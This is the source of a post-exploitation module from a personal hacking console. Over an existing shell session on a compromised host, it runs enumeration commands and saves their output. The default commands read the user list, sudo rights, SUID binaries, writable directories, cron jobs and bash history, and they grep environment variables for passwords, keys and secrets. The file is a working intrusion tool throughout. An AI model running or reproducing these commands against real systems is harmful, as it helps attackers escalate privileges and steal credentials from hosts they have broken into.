# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/post_ssh_enum.py — NEW FILE. Runs recon commands over SSH session.
import json
import os
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "post_ssh_enum",
    "category": "session",
    "description": "SSH recon — runs enum commands, saves output",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "SESSION_ID": "",
    "COMMANDS": "",       # empty = default set
    "TIMEOUT": "30",
}
REQUIRED = ["SESSION_ID"]

DEFAULT_COMMANDS = [
    ("whoami", "whoami; id"),
    ("hostname", "hostname; uname -a"),
    ("os", "cat /etc/os-release 2>/dev/null | head -5"),
    ("users", "cut -d: -f1 /etc/passwd | head -20"),
    ("sudo", "sudo -l 2>&1 | head -10"),
    ("suid", "find / -perm -4000 -type f 2>/dev/null | head -20"),
    ("network", "ifconfig 2>/dev/null || ip addr 2>/dev/null"),
    ("listening", "netstat -tulnp 2>/dev/null || ss -tulnp 2>/dev/null"),
    ("home", "ls -la ~ 2>/dev/null"),
    ("env", "env | grep -i -E 'flag|pass|key|secret' 2>/dev/null | head -10"),
    ("crontab", "crontab -l 2>/dev/null; ls /etc/cron.* 2>/dev/null"),
    ("history", "cat ~/.bash_history 2>/dev/null | tail -20"),
    ("writable", "find / -writable -type d 2>/dev/null | head -20"),
]


def _find_session(sid):
    base = "workspaces"
    if not os.path.isdir(base):
        return None
    for ws in os.listdir(base):
        p = f"{base}/{ws}/sessions/{sid}.json"
        if os.path.isfile(p):
            with open(p) as f:
                return json.load(f)
    return None


def _run_cmd_over_ssh(session, cmd, timeout):
    """Connect to session socket, run command, read output."""
    import socket
    target = session["target"]
    host, port = target.rsplit(":", 1)
    port = int(port)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    try:
        s.connect((host, port))
    except Exception as e:
        return None, str(e)

    try:
        s.sendall((cmd + "\n").encode())
        time.sleep(0.3)
        s.settimeout(timeout)
        data = b""
        start = time.time()
        while time.time() - start < timeout:
            try:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
                if len(data) > 100000:
                    break
                if data.endswith(b"$ ") or data.endswith(b"# "):
                    break
            except socket.timeout:
                break
        return data.decode("utf-8", "ignore"), None
    except Exception as e:
        return None, str(e)
    finally:
        try:
            s.close()
        except Exception:
            pass


def run(options, findings=None):
    sid = options["SESSION_ID"].strip()
    cmds_override = options.get("COMMANDS", "").strip()
    timeout = int(options.get("TIMEOUT", "30"))

    module("POST-EXPLOIT SSH ENUMERATION")
    info(f"Session: {sid}")

    session = _find_session(sid)
    if not session:
        err(f"session '{sid}' not found — check: sessions list")
        return

    info(f"Target: {session['target']}")

    # build command list
    if cmds_override:
        cmds = [(f"custom_{i}", c.strip()) for i, c in enumerate(cmds_override.split(";")) if c.strip()]
    else:
        cmds = DEFAULT_COMMANDS

    info(f"running {len(cmds)} command(s)")
    divider()

    results = {}
    for name, cmd in cmds:
        info(f"  [{name}] {cmd[:60]}")
        output, error = _run_cmd_over_ssh(session, cmd, timeout)
        if error:
            warn(f"    error: {error}")
            continue
        if not output:
            info("    (no output)")
            continue
        results[name] = output
        # print first lines
        lines = output.strip().splitlines()
        for line in lines[:5]:
            print(f"    {C.CYAN}{line[:100]}{C.RESET}")
        if len(lines) > 5:
            info(f"    ... +{len(lines) - 5} more lines")

    # save full output
    ws = findings.workspace if findings else "default"
    outdir = f"workspaces/{ws}/output"
    os.makedirs(outdir, exist_ok=True)
    out_path = f"{outdir}/ssh_enum_{sid}_{int(time.time())}.txt"
    with open(out_path, "w") as f:
        for name, out in results.items():
            f.write(f"\n===== {name} =====\n{out}\n")

    divider()
    info(f"full output: {out_path}")
    success(f"SSH enumeration complete — {len(results)} command(s) collected")
    if findings:
        findings.add_vuln({
            "type": "post_ssh_enum",
            "url": session["target"],
            "detail": f"enum output saved: {out_path}",
        }, severity="INFO")
